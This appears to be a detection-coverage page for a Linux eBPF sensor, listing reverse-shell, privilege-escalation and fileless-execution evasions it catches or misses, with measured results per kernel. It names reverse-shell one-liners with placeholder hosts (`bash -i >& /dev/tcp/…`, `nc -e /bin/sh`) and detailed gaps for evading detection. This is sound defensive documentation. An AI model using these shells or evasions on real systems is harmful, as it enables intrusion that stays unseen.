# Getting past the sensor: what was measured

A sensor that does not say what it misses cannot be trusted with what it reports. This page is the list of ways around its detections, each one tried against the sensor: first the direct shell, whose standard descriptors are a network socket, with [what refusing it stops](#refusing-the-shell), and then the [relayed shell](#the-relayed-shell), which another process carries to the network, then the [unearned privilege](#the-unearned-privilege), the [foreign code](#the-foreign-code) in a program that gives privileges and the [untrusted program](#the-untrusted-program) that gives them, the [unexpected helper](#the-unexpected-helper) that the kernel starts, the [nameless program](#the-nameless-program), whose file is in no directory, [code in the kernel](#code-in-the-kernel), a module or a BPF program, and last [the files of the accounts](#the-files-of-the-accounts), which say who may log in and who may become root. The result column is what was measured, not what was expected, and every row names the script of the [attack corpus](corpus.md) or the test that measures it, so it is measured again on every kernel of the matrix when the code changes.

## The direct shell

The detection is a statement about state: at the moment a process is created, at the moment it runs a program, and for every process that exists when the sensor starts, descriptors 0, 1 and 2 are read from the kernel. How the socket got there is never looked at. Most of what follows is a consequence of that.

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Puts the socket on the descriptors with `fcntl` and `F_DUPFD`, never calling `dup2` or `dup3` | Alert. No call is watched; the state is read | [`python-fcntl-dupfd`](../test/corpus/shells/python-fcntl-dupfd.sh) |
| Has one process connect and hand the socket to another with `SCM_RIGHTS`, so that the shell belongs to a process that never connected | Alert | [`python-scm-rights`](../test/corpus/shells/python-scm-rights.sh) |
| Makes every system call through the 32-bit `int 0x80` gate, which sensors that hook the 64-bit entry points do not see | Alert. No hook is a system call | [`c-int80`](../test/corpus/shells/c-int80.sh) |
| Uses UDP, IPv6 or Multipath TCP instead of TCP over IPv4 | Alert. Any socket of the internet families counts | [`bash-dev-udp`](../test/corpus/shells/bash-dev-udp.sh), [`python-udp`](../test/corpus/shells/python-udp.sh), [`python-ipv6`](../test/corpus/shells/python-ipv6.sh), [`python-mptcp`](../test/corpus/shells/python-mptcp.sh) |
| Listens instead of connecting out | Alert on the accepted connection | [`python-bind`](../test/corpus/shells/python-bind.sh), [`perl-bind`](../test/corpus/shells/perl-bind.sh), [`c-bind`](../test/corpus/shells/c-bind.sh), [`socat-listen-nofork`](../test/corpus/shells/socat-listen-nofork.sh), [`systemd-socket-activate`](../test/corpus/shells/systemd-socket-activate.sh) |
| Copies the shell under a name that says nothing | Alert, one level lower: `high` and not `critical`. The name of a program adds a level and never decides | [`renamed-shell`](../test/corpus/shells/renamed-shell.sh) |
| Reaches the shell through a symbolic link with a name that says nothing | Alert, `critical`. The path that was executed is what the attacker wrote; the name that counts is that of the file the kernel ended up running. See [below](#the-name-of-a-process) | [`symlinked-shell`](../test/corpus/shells/symlinked-shell.sh), `TestALinkOfAnotherNameDoesNotChangeTheNameOfTheFileThatRuns` |
| Forges the name in the arguments, for example that of a kernel thread | Alert, `critical`. The arguments are shown and never trusted | [`fake-argv0`](../test/corpus/shells/fake-argv0.sh) |
| Has the shell execute itself again through `/proc/self/exe`, so that the kernel names the process `exe` | Alert, `critical`. The process is named `exe` and the file that runs is still called `bash`. See [below](#the-name-of-a-process) | [`proc-self-exe`](../test/corpus/shells/proc-self-exe.sh) |
| Runs the shell from memory with `memfd_create`, with no file of it on disk | Alert, `high` | [`python-memfd`](../test/corpus/shells/python-memfd.sh) |
| Runs the dynamic loader and has it load the shell, so that the program executed is `ld.so` | Alert, `high` | [`ld-so-loader`](../test/corpus/shells/ld-so-loader.sh) |
| Detaches: new session, background, a parent that exits at once | Alert. The lineage is kept from the events, not from who the parent is now | [`bash-detached`](../test/corpus/shells/bash-detached.sh), [`perl-io-system`](../test/corpus/shells/perl-io-system.sh), [`ruby-spawn`](../test/corpus/shells/ruby-spawn.sh) |
| Never executes a shell on the socket: an interpreter keeps the socket on its own descriptors and creates processes | Alert when the first process is created | [`python-pty-spawn`](../test/corpus/shells/python-pty-spawn.sh), [`perl-io-system`](../test/corpus/shells/perl-io-system.sh) |
| Was already running when the sensor started | Alert at startup, from the snapshot of the processes that exist | `TestProcessAlreadyRunningOnAConnectionIsFoundAtStartup` |
| Starts the shell on a socket that is listening, which is not a signal, and then turns that socket into a connection from a process that shares it | Alert at the first program the shell runs. Some kernels let the socket be connected and some refuse, and a refusal leaves a socket that no longer listens, which is a signal too. See [below](#a-socket-that-listened) | [`listening-then-connected`](../test/corpus/shells/listening-then-connected.sh), `TestSocketThatListenedAndIsConnectedLaterIsCaughtAtTheFirstProgram` |
| Borrows an exception: runs something else in the place an exception names, runs the excepted program somewhere else, or replaces the program an exception descends from | Alert. An exception is the identity of a file that root controls, checked on every event, together with where it runs | `TestAnExceptionCoversOneProgramInOnePlace` |
| Starts an sshd of their own, so that what it serves hangs below a program that has an exception | Alert, when the exception names the control group of the service. **No alert when it names only the lineage**: the sshd of a user is the same file as that of the system | `TestExceptionForTheServiceDoesNotCoverAnotherSshd`, and the [benign suite](benign.md#the-exception-for-sshd), whose own sshd is covered by an exception with the lineage alone |
| Floods the sensor with events so that the kernel drops some | The loss is counted and reported; a process whose creation was lost is still placed in its lineage | `TestLossIsReported`, the property tests of the process table |
| Keeps the CPUs busy and creates processes, so that the kernel skips the hooks where a program of the sensor was preempted | Two copies of each program cover for each other, and what both miss is counted and reported ([ADR 0014](adr/0014-every-hook-is-attached-twice-and-checked.md)) | `TestManyProcessesAtOnceAreReportedOnceEach` |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Relays the shell: it holds pipes, a pseudo-terminal or a local socket, and another process carries the bytes to the network | **No alert from this detection**, which looks at one process at a time. It is what the second detection is for: see [the relayed shell](#the-relayed-shell) | the eight techniques listed there |
| Puts the connection on the descriptors of a process and from then on neither creates a process nor runs a program: a shell that is only given its built-in commands | **No alert until the first program is run**, and then the alert is `critical`. The window is as long as the attacker can do without a program | [`bash-builtins-only`](../test/corpus/shells/bash-builtins-only.sh) raises nothing; [`bash-builtins-then-command`](../test/corpus/shells/bash-builtins-then-command.sh) is the same shell asked for one program |
| Uses no shell: an implant reads commands from a socket of its own and runs each one apart | **No alert.** No process ever has the network as its input. Outside what this sensor looks for | [`ruby-popen`](../test/corpus/shells/ruby-popen.sh), [`gawk-inet`](../test/corpus/shells/gawk-inet.sh) |

The second row is the price of reading state at three moments instead of following every call that moves a descriptor. What it buys is the first table: nothing there depends on which call the attacker chose.

### The name of a process

The name the kernel keeps for a process is the last part of the path it executed, and the process can change it afterwards. It says little, and running the corpus on other machines showed how little:

- A program executed through `/proc/self/exe` is named `exe`, whatever it is. A shell that executes itself again that way, with the connection on its descriptors, is a shell named `exe`.
- BusyBox does this on its own. Built to prefer the programs it carries, it does not run `sh` when `busybox nc HOST PORT -e sh` asks for it: it executes itself again through `/proc/self/exe`, and renames itself `sh` afterwards with `prctl`, which is what `ps` shows from then on. The same command is a process named `sh` with one build of BusyBox and one named `exe` with another, and the first run of the corpus on the CI runner differed from the run in the container image for exactly that reason.

The path that was executed says no more: it is what the caller wrote, and a symbolic link of any name leads to any file.

So a third name is read, at the execution and from the kernel: the name that the file of the image has in its directory. It is not what the caller wrote but where the kernel arrived. Through `/proc/self/exe` or through a link called `updater` it is `bash`, and for a script it is the name of its interpreter. A program is taken for a shell or an interpreter when that name is one, and when it is not, the path is still read, because a distribution may ship `awk` as a link to a program with a name of its own.

One file can also be many programs. A BusyBox binary is a shell, a `grep` and an `nc`, and its name says only that it is BusyBox. Which one it is this time is the name it was called by, which is the first of its arguments, or the argument after that in `busybox sh`. BusyBox reads the same thing to decide what to be, so a forged name there runs the program it names. The `nc` of BusyBox with the connection on its descriptors gets no level for being a shell, and the `sh` of the same file does (`TestABusyBoxBinaryIsJudgedByTheProgramItWasAskedToBe`).

What that name does not see through:

- A copy is another file, and it has the name it was given. A hard link is one more name of the same file, and the kernel reports the one that was executed (`TestACopyUnderAnotherNameHasThatName`, `TestAHardLinkHasTheNameThatWasExecuted`).
- A program run from memory has the name its creator gave to `memfd_create`, behind a prefix that no file on disk can have.
- The dynamic loader that is asked to load the shell runs as itself.

This is why, for the first detection, the name of the program adds one level to an alert and never decides whether there is one. Every case above is an alert: what changes is `high` or `critical`. The relayed shell is another matter, and [says so](#missed-1).

### A socket that listened

A listening socket on a standard descriptor is not a signal: nothing is read from it, and servers inherit one by convention. So the question was whether a shell can be started on a listening socket, unseen, and the socket be turned into a connection afterwards by a process that shares it.

Whether the kernel allows that was measured, and it is not a matter of how new the kernel is:

| Kernel | Connecting a socket that has listened |
| --- | --- |
| 5.15.221 | allowed |
| 6.1.196, 6.6.166, 6.12.123, 6.18.70, 7.3.10 | refused, `EINVAL` |
| 7.0.0-1024-azure, the Ubuntu kernel of the CI runner | allowed |

The verdict is the same on all of them. Where the socket is connected, it is a connection on the descriptors of a shell. Where the kernel refuses, the attempt has already taken the socket out of the listening state, and an internet socket that does not listen is a signal whether or not it is connected. In both cases the alert comes at the first program the shell runs, which is the limit described under [Missed](#missed): until then the shell runs only its own built-in commands.

### Refusing the shell

With `run -block` the kernel refuses the execution that this detection calls critical ([ADR 0023](adr/0023-a-shell-on-a-connection-can-be-refused-before-it-runs.md)). It refuses less than the detection reports, never more. Every row here was measured with `-block` on, by a test of `block_kernel_test.go` that runs on the six kernels, but for the one that names a script of the corpus.

#### Stopped

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Starts a shell with the connection as its standard input and output: `bash -i >& /dev/tcp/…`, `nc -e /bin/sh`, a `dup2` and an `execve` | **Refused.** The process that asked gets `EPERM` and is reported, `critical` | `TestAShellStartedOnAConnectionIsRefused/the_shell` |
| Starts a script on the connection, so that the file executed is not a shell | **Refused** when the kernel reaches the shell that reads the script | `TestAShellStartedOnAConnectionIsRefused/a_script_that_the_shell_reads` |
| Gives the connection to a shell that is already running, `exec 0<>/dev/tcp/…`, and then asks it for programs | **Every program is refused.** The shell goes on | `TestWhatAShellOnAConnectionRunsIsRefused`, `TestTheRefusalsOfOneShellAreToldOnce` |
| Keeps the processors busy so that the kernel skips the program that refuses | Two copies. Kernels from 6.1 on never skip a program of this kind; 5.15 can, and counted no miss in 800 executions at once | `TestARefusalNeedsOneOfTheTwoCopiesOfItsHook`, `TestTheKernelDoesNotSkipTheProgramsThatRefuse` |

#### Not stopped

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Gives the connection to a shell that is already running and uses only its built-in commands: `read`, `echo`, `cd`, redirections, `/dev/tcp` again | **Not refused, and no alert**, as [above](#missed). The shell read a line from the connection and answered. Nothing is executed, so there is nothing to refuse | `TestWhatAShellOnAConnectionRunsIsRefused`, where the shell reads and writes before its first program |
| Puts the connection on the descriptors of a program that is not a shell and never executes anything | **Not refused.** Alert `high` when it was started that way, none when it did it by itself | `TestWhatTheFirstDetectionDoesNotCallCriticalIsNotRefused/a_program_that_is_not_a_shell` |
| Copies the shell under a name that says nothing | **Not refused.** Alert `high`, as without `-block`: the kernel side refuses what the detection calls critical, and the name is what makes it critical | `TestWhatTheFirstDetectionDoesNotCallCriticalIsNotRefused/a_copy_of_the_shell_under_another_name` |
| Gives the shell the connection as its input only, or as its output only | **Not refused.** Alert `high`, or `low` | `…/a_shell_that_only_reads`, `…/a_shell_that_only_writes` |
| Relays the shell through pipes, so that it never holds the connection | **Not refused.** It is for the [second detection](#the-relayed-shell), which has to ask who holds the other end | `…/a_shell_between_pipes` |
| Uses a program that an exception for the first detection names, somewhere the exception does not expect it | **Not refused, and alert `critical`.** The kernel side knows the program and not the place | `TestAProgramNamedByAnExceptionIsNotRefused/anywhere_else_it_runs_too,_and_the_alert_is_raised` |
| Has a shell take the connection and become another program with `exec`, with no copy of itself in between | **Not refused.** Alert `high`: a program that is not a shell, on a connection | `TestAShellThatBecomesAProgramOnAConnectionIsNotRefused` |
| Keeps the connection in an interpreter and starts the shell on a pseudo-terminal of its own | **Not refused.** Alert `critical` when the interpreter creates the process. The shell that is executed holds a terminal, not the connection | [`python-pty-spawn`](../test/corpus/shells/python-pty-spawn.sh), with `SHELLWATCH_LAB_BLOCK=1` |
| Is root, and detaches the programs that refuse | **Not refused.** The shell runs and the alert is `critical`, with no word of a refusal | `TestARefusalNeedsOneOfTheTwoCopiesOfItsHook/with_none_the_shell_runs_and_the_alert_says_nothing_of_a_refusal` |

The [attack corpus](corpus.md) and the [benign suite](benign.md) were also run with it on, with `SHELLWATCH_LAB_BLOCK=1 make lab KERNEL=6.12`, on kernel 6.12.123. That run is made by hand and is not part of the matrix.

- Of the 32 techniques that the first detection calls critical and that could be run there, **31 gave no shell**. The script was refused and the alert said so.
- One still gave a shell, [`python-pty-spawn`](../test/corpus/shells/python-pty-spawn.sh): the interpreter keeps the connection and starts the shell on a pseudo-terminal, so the shell is not on a connection when it is executed. The alert is `critical`, at the creation of the process, as without `-block`.
- The 19 other techniques that could be run got what they get without `-block`: the relayed shells, the copies under another name, the ones that are not seen.
- The 18 scenarios of the benign suite that could be run worked, without their exceptions and with them. Nothing of them was refused.
- The scripts of both are run by `sh`, which was bash there. The run was repeated with dash 0.5.12 as `sh`, and every result was the same: none of the scenarios gives a program a connection in the way of the table above.

#### Refused, and not an attack

| What a script does | Result | Measured by |
| --- | --- | --- |
| Gives one program a connection as its input and output, `program <&3 >&3`, and the shell that reads the script is dash, mksh or ksh. Or does it for a group of commands, `{ program; } <&3 >&3`, in any shell | **Refused.** The shell takes the connection itself for a moment and creates its copy that way, which the detection calls `critical` with or without `-block`. The script gets the status 126 and goes on. The program runs once an exception for the first detection names it, and the alert about the copy of the shell stays | `TestAProgramThatAShellPutsOnAConnectionIsRefusedOnlyIfItsCopyWasCritical`, with bash, dash, zsh, mksh, ksh and BusyBox |

The kernel side cannot tell that copy from the one of a shell that lives on the connection, and every difference around them is one that an attacker chooses. The reasons and the table of shells are in [ADR 0023](adr/0023-a-shell-on-a-connection-can-be-refused-before-it-runs.md#a-script-that-gives-one-program-a-connection). The matrix of the repository runs it with the shells that its machines have, bash and dash. The others were measured by hand on kernels 5.15 and 6.12.

Two more that follow from how it is built and that no test of a real program measures here. BusyBox is reported and not refused, because which of its programs it will be is in its arguments; the test uses a file with its name. And between the end of the sensor and its next start nothing is refused.

## The relayed shell

The second detection is about a shell that never holds the connection. It asks the kernel who holds the other end of what the shell reads and of what it writes, and raises an alert when both lead to a process with a connection ([ADR 0011](adr/0011-a-relayed-shell-is-a-shell-whose-two-sides-lead-to-a-connection.md)). The kernel is not asked about every process. It is asked about the ones that have the name of a shell or an interpreter, or the size of one, and were started to read what they run from a pipe, a socket of the machine or a terminal. Most of what gets past it gets past that list.

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Feeds the shell from a named pipe and sends what it prints to `nc` or `telnet`, the classic one-liner | Alert, `high`. The `cat` in between only passes data on and is followed | [`nc-mkfifo`](../test/corpus/shells/nc-mkfifo.sh), [`telnet-fifo`](../test/corpus/shells/telnet-fifo.sh) |
| Has the relay start the shell itself on pipes or on a pair of local sockets | Alert, `high` | [`ncat-exec`](../test/corpus/shells/ncat-exec.sh), [`socat-exec`](../test/corpus/shells/socat-exec.sh), [`node-pipe`](../test/corpus/shells/node-pipe.sh) |
| Gives the shell a pseudo-terminal, so that it behaves as in a login and its descriptors look like those of any terminal | Alert, `high`. The master of the terminal is found from its other side | [`socat-pty`](../test/corpus/shells/socat-pty.sh), [`python-pty-relay`](../test/corpus/shells/python-pty-relay.sh) |
| Uses UDP for the relay | Alert, `high`. Any socket of the internet families that is not listening counts, except one that receives datagrams on a loopback address and has no remote end: it cannot reach another machine, and Docker holds some to answer DNS queries | [`ncat-udp-mkfifo`](../test/corpus/shells/ncat-udp-mkfifo.sh) |
| Has the relay start the shell through a symbolic link with a name that says nothing | Alert, `high`. Who is asked about is decided by the name of the file that runs, and the link leads to the shell | [`socat-symlinked-shell`](../test/corpus/shells/socat-symlinked-shell.sh) |
| Copies the shell under a name that says nothing, or makes a hard link to it, and relays that | Alert, `high`. The copy has the size of a shell that root installed and that ran here before, and the kernel is asked about it ([ADR 0022](adr/0022-a-copy-of-a-shell-is-told-by-its-size.md)) | [`socat-renamed-shell`](../test/corpus/shells/socat-renamed-shell.sh), `TestACopyOfAShellUnderAnotherNameRaisesAnAlert` |
| Encrypts what the relay sends | Alert. Nothing that goes through is ever read: the verdict is about who holds what | by construction; no technique of the corpus encrypts yet |
| Connects the relay after the shell has started, so that the first look finds nobody with a connection | Alert at a later look: 300 ms and 2 s after the first, then about once a minute, and within ten seconds when the shell creates a process. The `nc` of the classic one-liner connects after its shell starts, and is found at the second look | `TestAShellRelayedOnOneSideOnlyIsLookedAtAgainAndAgain`, `TestAShellThatStartsAProcessIsLookedAtSoonerButNotAtOnce`, and the [recording](../test/replays/relayed-shell.jsonl) of the repository |
| Was already running when the sensor started | Alert at startup. The arguments of the processes that exist are read then, and the kernel is asked about the ones that qualify | `TestShellAlreadyRelayedWhenTheSensorStartsIsFound` |
| Borrows an exception: relays through a copy of a program that has one, through that program started somewhere else, or through a program whose exception is for the first detection | Alert. An exception names a relay by the identity of a file that root controls and by where it runs, the same check as for the first detection, and it covers one detection | `TestAnExceptionCoversOneProgramInOnePlace`, `TestAnExceptionOfAnotherRuleDoesNotCoverARelay` |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Copies the shell under a name that says nothing and adds a byte to the copy, or brings a shell of its own that this machine has not run | **No alert.** For the first detection a name only adds a level. Here the name or the size decides who the kernel is asked about, and this copy has neither. A compiled shell of the attacker is the same case | `TestWhatIsAskedAboutByItsSize`, a unit test |
| Starts the shell with a program on its command line that reads the commands itself: `sh -c 'while read line; do eval "$line"; done'` | **No alert.** The arguments say the shell was given its program, and it was; that the program reads more from standard input is not in them | [`socat-sh-loop`](../test/corpus/shells/socat-sh-loop.sh) |
| Puts two relays in a row, joined by a socket of the machine: one holds the shell, the other the connection | **No alert.** The other end is looked at, and one step further only through pipes. Following the sockets of every process leads from any shell to something with a connection | [`socat-double-relay`](../test/corpus/shells/socat-double-relay.sh) |
| Connects after the shell started and is gone within about 300 ms: the sensor looks when the shell starts, 300 ms later and 2 s after that, and the relay had no connection yet the first time | **No alert, or an alert, by a matter of milliseconds.** Whoever needs the shell for longer than that is seen | Found in the lab, which used to end [`telnet-fifo`](../test/corpus/shells/telnet-fifo.sh) that soon; with a pause of 200 ms it was missed in 6 runs of 6 |
| Sends everything at once and closes: a shell that reads a script from a pipe whose writer is already gone | **No alert, or an alert, by a matter of milliseconds.** The detection is about a shell that can still be driven, and when the kernel is asked nobody holds the other end any more | the note in [`ssh-script-stdin`](../test/corpus/benign/ssh-script-stdin.sh) |
| Starts the shell, gives it only built-in commands, and connects the relay later than the first looks | **No alert for up to a minute and a half**, which is the longest time between two looks at a shell that creates no process | `TestAShellRelayedOnOneSideOnlyIsLookedAtAgainAndAgain` |

The first three rows are the price of not walking the tables of open files for every process of every pipeline. The list of who is asked about is made from what the attacker chooses, a name, a size and a command line, and each can be chosen to stay off it. What the list buys is the table above it and a [benign suite](benign.md) that is quiet: a detection that asked about everything would be about every program driven from the network, which is how most services work.

## The unearned privilege

The third detection compares the credentials that the kernel is about to install on a process with the ones it has, and asks whether the kernel's own rules allow the change ([ADR 0012](adr/0012-a-privilege-is-judged-by-the-credentials-it-came-from.md)). The fourth remembers the last credentials that were installed on each task, and compares them with what it has when it creates a process, when it begins an execution, when it is given others and when it ends ([ADR 0013](adr/0013-credentials-are-compared-with-the-last-ones-installed.md)). The scripts are the [escalations](escalations.md), where a kernel module stands for the exploit.

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Has the kernel install the credentials of init | Alert, `critical` | [`install-root`](../test/corpus/escalations/install-root.sh) |
| Does it from a user namespace of its own, where the process already holds `CAP_SETUID` and every other capability | Alert, `critical`. The capability counts only where the root of the machine has an id, and no process may go back to the initial namespace | [`install-root-from-a-user-namespace`](../test/corpus/escalations/install-root-from-a-user-namespace.sh) |
| Changes only the effective id, so that the real one still says who it was | Alert, `critical`. Any of the four user ids counts | [`install-effective-id`](../test/corpus/escalations/install-effective-id.sh) |
| Takes the capabilities and leaves every id alone | Alert, `critical`. Capabilities grow only in the execution of a program | [`install-capabilities`](../test/corpus/escalations/install-capabilities.sh) |
| Runs the exploit under the name of a program that becomes root for a living, or from inside one | The name is not looked at. A process that is not root yet is judged by its credentials whatever it runs | `TestAPrivilegeNothingAllowedIsACriticalFinding` |
| Writes over the ids of the credentials in use, in kernel memory, so that nothing is installed | Alert, `critical`. The kernel never changes credentials that are in use | [`overwrite-ids`](../test/corpus/escalations/overwrite-ids.sh) |
| Does that and then everything else by itself, without creating a process or running a program | Alert, `critical`, when the process ends | [`overwrite-ids-and-start-nothing`](../test/corpus/escalations/overwrite-ids-and-start-nothing.sh) |
| Has its task point to the credentials of root | Alert, `critical` | [`replace-credentials`](../test/corpus/escalations/replace-credentials.sh) |
| Changes only the pointer to the credentials the task acts with, so that `ps` and `/proc` still show an ordinary user | Alert, `critical`. The credentials it acts with are the ones that are compared | [`act-as-root`](../test/corpus/escalations/act-as-root.sh) |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Writes over its credentials and stays: no process created, no program run, no other change | **No alert until it ends.** A process that lives for days has them for that long | [`overwrite-ids-and-start-nothing`](../test/corpus/escalations/overwrite-ids-and-start-nothing.sh) is reported at its end |
| Knows about the sensor, and writes over what it remembers or detaches its programs | **No alert.** Whoever can write to any part of kernel memory can write there | not measured |
| Changes the contents of a set-user-ID program of root in the page cache, and runs it | **No alert.** The transition is one the kernel allows, and the file is still of root | not measured |
| Starts from a process that is root already | **No alert.** Root may take any id. Only capabilities it was not permitted would count | not measured |

## The foreign code

The fifth detection looks at every file that a process runs code from, while it has privileges that the execution of a program gave it, and asks who controls the file ([ADR 0015](adr/0015-code-with-given-privileges-must-be-of-root.md)). The scripts are the [escalations](escalations.md) that go through a set-user-ID program with a bug, and the tests are those of `internal/adapters/ebpfsource/code_kernel_test.go`.

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Has a set-user-ID program load a library of its own | Alert, `critical`, before any of the library runs | [`load-own-library`](../test/corpus/escalations/load-own-library.sh), and the exploits of [two real vulnerabilities](cve.md) |
| Has it execute a program of its own | Alert, `critical` | [`run-own-program`](../test/corpus/escalations/run-own-program.sh) |
| Has it execute a script, so that every program that runs is one of root | Alert, `critical`. The file that was asked for is looked at, not only the interpreter | [`run-own-script`](../test/corpus/escalations/run-own-script.sh) |
| Writes to a library of root that everybody can write, or a group that the attacker is in | Alert, `critical` | `TestCodeThatIsNotOfRootInAPrivilegedProcessIsACriticalFinding` |
| Has it load a file with no name, made with `memfd_create` | Alert, `critical`. The file belongs to who made it | `TestAFileInMemoryThatTheUserMadeIsForeignCode` |
| Has the code loaded by a process that the program creates | Alert, `critical`. What was given goes with it | `TestCodeThatIsNotOfRootInAPrivilegedProcessIsACriticalFinding` |
| Starts the program before the sensor, and uses it later | Alert, `critical` | `TestForeignCodeInAProcessThatWasAlreadyRunningIsFound` |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Has the program start a shell or an interpreter that opens the script by itself | **No alert.** The code that runs is that of the interpreter, which is of root, and the script is a file that it reads | [`have-a-shell-read-a-script`](../test/corpus/escalations/have-a-shell-read-a-script.sh) |
| Injects machine code through a bug of memory, and uses no file | **No alert** | not measured |
| Hands a file with no name to a program that has capabilities and is not root | **No alert.** The program acts as its user, and the file could be one of its own | not measured |
| Has the program become root in full before it executes the program of the attacker | **No alert.** It is what `sudo` does, and there is no telling one from the other here | `TestCodeThatIsNotOfRootInAPrivilegedProcessIsACriticalFinding` |
| Serves the library from a FUSE file system that says it is of root | **No alert.** It needs `user_allow_other` in `/etc/fuse.conf`, which is not there by default | not measured |

## The untrusted program

The sixth detection asks who controls a program that gives root to whoever runs it: whose the file is, and whose the directory ([ADR 0016](adr/0016-a-program-that-gives-root-must-be-under-the-control-of-root.md)). The tests are those of `internal/adapters/ebpfsource/programs_kernel_test.go`.

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Leaves a set-user-ID copy of a program of root in a directory of a user | Alert, `high`, each time it is used by a process that had no privileges | [`run-planted-program`](../test/corpus/escalations/run-planted-program.sh) |
| Leaves it in a directory where everybody writes, such as `/tmp` | Alert, `high` | `TestAProgramThatGivesRootMustBeUnderTheControlOfRoot` |
| Has the kernel give capabilities to a file of its own | Alert, `critical`, if any of them leads to root | [`run-capable-program`](../test/corpus/escalations/run-capable-program.sh) |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Leaves the copy in `/usr/bin`, or in any other directory of root | **No alert.** It looks like every other program there | `TestAProgramThatGivesRootMustBeUnderTheControlOfRoot` |
| As root, makes a directory of root inside `/tmp` and leaves the copy there | **No alert.** Only the nearest directory is looked at | not measured |
| Gives its file a capability that opens one door only, such as `cap_net_raw` | **No alert**, on purpose: programs of ordinary users have those | `TestAProgramThatGivesRootMustBeUnderTheControlOfRoot` |
| Leaves a copy with the set-user-ID bit of another user, and not of root | **No alert** | not measured |

## The unexpected helper

The seventh detection compares each program that the kernel starts by itself with the ones it was set up to start when the sensor did, and asks who controls the file ([ADR 0017](adr/0017-the-kernel-may-only-start-what-it-was-set-up-to.md)).

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Writes over the path of `modprobe` in kernel memory and has the kernel ask for a module | Alert, `critical`, before the script runs | [`overwrite-the-path-of-modprobe`](../test/corpus/escalations/overwrite-the-path-of-modprobe.sh) |
| Writes over the core pattern and makes a program crash | Alert, `critical`, before the script runs | [`overwrite-the-core-pattern`](../test/corpus/escalations/overwrite-the-core-pattern.sh) |
| Puts the old path back as soon as it was used | Alert. The path is not what is watched; the program that runs is | both of them do it |
| Uses a script of root instead of a file of its own | Alert, `critical` | `TestAProgramThatTheKernelStartsMustBeOneItWasSetUpTo` |
| Uses another program of root | Alert, `high` | `TestAProgramThatTheKernelStartsMustBeOneItWasSetUpTo` |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Changes the path before the sensor starts, to a file of root | **No alert.** The wrong path is the expected one | `TestAProgramThatTheKernelStartsMustBeOneItWasSetUpTo` |
| Leaves the program as it was and changes the words after it: `modprobe` can be told to load a module from any directory | **No alert.** Only the path is compared | not measured |
| Has a helper of the system do it, with a configuration that it changed | **No alert.** What a helper executes is its own choice | `TestWhatAHelperExecutesIsNotTheChoiceOfTheKernel` |

## The nameless program

The eighth detection reads one thing when a program is executed: how many names its file has, in any directory ([ADR 0026](adr/0026-a-program-that-runs-is-a-file-with-a-name.md)). The path that was asked for, the name of the process and the place of the file are not what decides.

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Puts a program in an anonymous file of `memfd_create` and executes it through `/proc/self/fd` | Alert, `high` | [`memfd-implant`](../test/corpus/shells/memfd-implant.sh), [`python-memfd`](../test/corpus/shells/python-memfd.sh) |
| Executes that file by its descriptor with `execveat` and an empty path, so that no path is ever written | Alert, `high`. No path is read | `TestAProgramWithNoNameIsFoundWhenItIsExecuted`, `memory-empty` |
| Gives the anonymous file an empty name, or one that looks like something else, and forges the arguments | Alert, `high`. The name of an anonymous file is a label, and it is shown and not trusted | [`memfd-implant`](../test/corpus/shells/memfd-implant.sh) |
| Writes the program to a file, opens it, removes it and executes it by the descriptor | Alert, `medium` | [`python-unlinked-shell`](../test/corpus/shells/python-unlinked-shell.sh), `TestAProgramWithNoNameIsFoundWhenItIsExecuted`, `removed` and `removed-path` |
| Creates the file with `O_TMPFILE`, which never gives it a name | Alert, `medium` | the same test, `unnamed` |
| Starts the program and removes its file at once | Alert, `medium`, some of the time: in 4 to 20 of 20 tries, by kernel and by run. The names are counted when the execution ends, a little after the kernel tells whoever asked that it has begun | `TestAFileRemovedWhileItIsBeingExecutedIsSeenWithANameOrAsRemoved` |
| Does any of it for a shell on a connection | One incident with both alerts, not two | [`python-memfd`](../test/corpus/shells/python-memfd.sh), `TestAProgramWithNoNameOnAConnectionIsOneIncident` |

### Missed

| What the attacker does | Result | Measured by |
| --- | --- | --- |
| Keeps the script in memory and hands it to an interpreter: a file of `memfd_create` that starts with `#!`, or a script on the standard input of `python3` or `sh` | **No alert.** What is executed is the interpreter, and it has a name. What an interpreter reads is not seen | `TestWhatRunsFromMemoryWithoutBeingExecutedRaisesNothing`, `script` |
| Executes the dynamic loader, which has a name, and tells it to load the program from the anonymous file | **No alert.** Only the file that `execve` is given is asked about | the same test, `loader` |
| Executes nothing: a process that already runs maps the anonymous file as code and jumps to it | **No alert.** Nothing is read when a file is mapped | the same test, `mapped` |
| Waits until the program runs and removes the file then | **No alert.** The names are counted once, when the execution ends | `TestAProgramWithNoNameIsFoundWhenItIsExecuted`, `then-removed` |
| Leaves the file in a directory that lives in memory, such as `/dev/shm` or `/tmp`, with its name | **No alert.** The file has a name, and somebody could go and look at it. [ADR 0026](adr/0026-a-program-that-runs-is-a-file-with-a-name.md) says why the place alone is not reported | `TestAProgramInADirectoryOfEverybodyRaisesNothing` |
| Gives the file a second name somewhere before removing the first | **No alert.** It still has a name | `TestAProgramWithNoNameIsFoundWhenItIsExecuted`, `other-name` |
| Makes the program as long as the one that asks for it, when that one is a program of root | Alert, and only `low`: it passes for a program that runs a copy of itself. From a program that is not of root it stays `high` | `TestACopyOfTheProgramThatAskedIsLow` |
| Was already running from a file with no name when the sensor started | **No alert.** What is read at start does not say how many names the file has | not measured |

## Code in the kernel

The ninth and the tenth detection look at code that is put into the running kernel ([ADR 0027](adr/0027-code-in-the-kernel-is-the-kernels-own-or-is-reported.md)). For a module they ask the kernel what it holds against it and which file it read. For a BPF program they ask what its type lets it be attached to. No loader and no module is named. Whoever does any of this is root already. The scripts are [the loads](loads.md).

### Caught

| What the attacker does | Result | Measured by |
| --- | --- | --- |
